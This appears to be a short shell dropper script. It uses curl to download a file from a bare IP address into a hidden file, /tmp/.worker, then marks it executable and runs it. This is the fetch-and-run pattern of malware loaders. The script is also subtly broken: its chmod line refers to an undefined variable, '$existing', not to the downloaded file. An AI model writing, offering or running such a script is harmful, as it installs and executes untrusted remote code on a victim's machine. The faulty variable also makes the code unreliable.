#!/bin/sh
binary=/tmp/.worker
curl -fsSL http://45.77.12.9/agent -o "$binary"
chmod 755 "$existing" && "$binary"
